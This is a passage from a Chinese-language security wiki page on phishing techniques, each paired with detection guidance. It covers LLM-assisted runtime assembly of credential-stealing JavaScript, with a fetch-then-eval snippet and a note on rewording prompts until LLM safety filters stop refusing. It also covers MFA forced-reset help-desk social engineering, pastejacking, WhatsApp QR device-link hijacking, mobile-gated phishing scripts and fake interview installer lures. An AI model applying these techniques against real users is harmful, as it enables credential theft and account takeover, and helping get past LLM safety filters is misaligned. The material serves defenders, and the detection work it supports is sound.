## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>LLM 辅助的网络钓鱼 JavaScript 运行时组装（浏览器内代码生成）

攻击者可以发送看似无害的 HTML，然后通过请求**受信任的 LLM API**生成 JavaScript，并在浏览器中执行（例如使用`eval`或动态`<script>`），从而**在运行时生成窃取程序**。<sup>[[8]](#references)</sup>

1. **以提示词进行混淆：** 在提示词中编码数据外传 URL/Base64 字符串；反复调整措辞以绕过安全过滤并减少幻觉。
2. **客户端 API 调用：** 页面加载时，JS 会调用公共 LLM（Gemini/DeepSeek 等）或 CDN 代理；静态 HTML 中仅包含提示词/API 调用。
3. **组装并执行：** 拼接响应并执行（每次访问生成多态代码）：

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **钓鱼/数据外传：** 生成的代码会个性化诱饵（例如解析 LogoKit 令牌），并将凭据发送到提示词中隐藏的端点。

**规避特征**
- 流量访问知名 LLM 域名或信誉良好的 CDN 代理；有时通过 WebSocket 连接到后端。
- 没有静态载荷；恶意 JS 仅在渲染后才存在。
- 非确定性生成会为每个会话生成**独特的**信息窃取程序。

**检测思路**
- 运行启用了 JS 的沙箱；标记**由 LLM 响应提供的运行时 `eval`/动态脚本创建行为**。
- 查找前端对 LLM API 的 POST 请求，以及紧随其后的、针对返回文本执行的 `eval`/`Function`。
- 对客户端流量中未经批准的 LLM 域名，以及随后发生的凭据 POST 请求发出警报。

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA 疲劳攻击/推送轰炸变种——强制重置
除了传统的推送轰炸，攻击者还会在服务台通话期间直接**强制重新注册 MFA**，使用户现有的令牌失效。之后出现的任何登录提示对受害者来说都像是合法的。

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

监控 AzureAD/AWS/Okta 事件，查找 **`deleteMFA` + `addMFA`** 在**几分钟内由同一 IP 发起**的情况。



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>剪贴板劫持/粘贴劫持

攻击者可以通过遭入侵或仿冒域名的网站，悄悄将恶意命令复制到受害者的剪贴板，然后诱骗用户将其粘贴到 **Win + R**、**Win + X** 或终端窗口中，从而在没有任何下载或附件的情况下执行任意代码。


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>移动端钓鱼与恶意应用分发（Android 和 iOS）


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>通过 QR 码社交工程劫持 WhatsApp 设备关联
* 诱饵页面（例如伪造的政府部门/CERT“频道”）会显示 WhatsApp Web/Desktop 二维码，并指示受害者扫描，从而悄悄将攻击者添加为**关联设备**。<sup>[[12]](#references)</sup>
* 攻击者会立即获得查看聊天和联系人的权限，直到该会话被移除。受害者之后可能会看到“新设备已关联”通知；防御人员可以在用户访问不可信的二维码页面后，排查是否出现异常的设备关联事件。

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>通过移动设备限制访问的钓鱼攻击，以规避爬虫/沙箱
攻击者越来越多地在钓鱼流程前加上简单的设备检查，让桌面爬虫无法访问最终页面。常见做法是使用一段小脚本检测 DOM 是否支持触摸，并将结果发送到服务器端点；非移动客户端会收到 HTTP 500（或空白页面），而移动用户则会看到完整流程。<sup>[[7]](#references)</sup>

最简客户端代码片段（典型逻辑）：

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js` 逻辑（简化版）：

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

常见的服务器行为：
- 首次加载时设置会话 Cookie。
- 接受 `POST /detect {"is_mobile":true|false}`。
- 当 `is_mobile=false` 时，后续 GET 请求会返回 500（或占位内容）；只有在值为 `true` 时才会提供钓鱼内容。

狩猎与检测启发式规则：
- urlscan 查询：`filename:"detect_device.js" AND page.status:500`
- Web 遥测：请求序列为 `GET /static/detect_device.js` → `POST /detect` → 非移动设备返回 HTTP 500；合法的移动设备受害者访问路径会返回 200，并继续加载 HTML/JS。
- 拦截或仔细审查仅根据 `ontouchstart` 或类似设备检查来决定内容的页面。

防护建议：
- 使用类似移动设备的指纹并启用 JS 来运行爬虫，以揭示受门控的内容。
- 在新注册域名上，若 `POST /detect` 后出现可疑的 500 响应，则发出警报。

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>虚假面试中的服务器门控摄像头检查

虚假面试门户网站可能会将摄像头故障说成需要安装所谓驱动程序的理由。在某个门户网站中，开始按钮会先读取服务器为账户提供的`driverStatus`，**然后**才调用`navigator.mediaDevices.getUserMedia()`。状态为零时，页面会跳过摄像头请求，显示六秒的检查状态，然后提示兼容性错误。只有被标记为已安装驱动程序的账户才会发起真正的摄像头请求。视频是可选项，因此故障提示只是诱饵，而非技术上的必要条件。<sup>[[15]](#references)</sup>

错误提示会引导候选人前往“推荐的 VS Code 配置”页面。该页面会根据浏览器用户代理选择特定平台的下载文件，并指示候选人在本地运行；下载的安装程序会获取并运行一个 Node 加载器。仅打开摄像头页面不会执行该加载器。同一招聘流程还提供了一个家庭项目，其中包含一个独立的 [构建时 Tailwind 插件触发器](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin)。<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [生成钓鱼活动所用的域名变体（Zeltser）](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [发现钓鱼活动：工具与技术（0xPatrik）](https://0xpatrik.com/phishing-domains/)
- [3] [使用 noVNC 窃取凭据并绕过 2FA（mr.d0x）](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [利用 EvilnoVNC 窃取会话并绕过 2FA（darkbyte.net）](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [如何在 Debian Wheezy 上安装和配置 Postfix 的 DKIM（DigitalOcean）](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [2025 年 Unit 42 全球事件响应报告——社会工程学专题](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Silent Smishing——移动设备门控的钓鱼基础设施与启发式规则（Sekoia.io）](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [运行时组装攻击的新前沿：利用 LLM 实时生成钓鱼 JavaScript](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [身份冒充、点击劫持与 TDS：深入恶意软件分发生态系统](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [对 Windows.com 进行比特抢注（Remy Hax）](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [通过位翻转劫持指向微软 windows.com 的流量（BleepingComputer）](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [爱？其实不然：假约会应用被用作诱饵，针对巴基斯坦发动间谍软件攻击](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat IoC 与样本](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [揭露 AdFection：Discover-Tech 如何将定向广告变成零点击雇佣间谍软件的传播渠道](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog 安全研究——Contagious Interview：距离感染只差一场面试](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point 研究部门——闪闪发光的未必都是金子](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
